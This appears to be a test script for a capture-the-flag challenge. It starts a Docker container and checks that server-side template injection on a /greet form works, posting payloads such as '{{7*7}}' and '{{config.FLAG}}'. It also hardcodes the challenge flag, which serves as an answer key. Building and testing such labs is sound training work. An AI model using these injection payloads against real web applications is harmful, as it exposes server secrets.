#!/usr/bin/env bash
set -e
cd "$(dirname "$0")"
PORT=8009
FLAG="OWL{sst1_fl4sk_j1nj4_pwn3d_9c4e7a}"
BASE="http://127.0.0.1:$PORT"
echo "=== challenge-09-template-me ==="
docker compose up -d --build
for i in $(seq 1 30); do curl -sf $BASE/ >/dev/null && break || sleep 1; done
echo "[+] up"
if curl -sf $BASE/ | grep -q "$FLAG"; then echo "FAIL leaked on homepage"; exit 1; fi
# SSTI probe
if ! curl -sf -X POST -d "name={{7*7}}" $BASE/greet | grep -q "49"; then echo "FAIL SSTI 7*7"; docker compose logs; exit 1; fi
echo "[+] SSTI 7*7 OK"
if ! curl -sf -X POST --data-urlencode "name={{config.FLAG}}" $BASE/greet | grep -q "$FLAG"; then echo "FAIL flag via SSTI"; curl -s -X POST --data-urlencode "name={{config.FLAG}}" $BASE/greet | head -n 30; exit 1; fi
echo "[PASS] flag via SSTI"
docker compose down
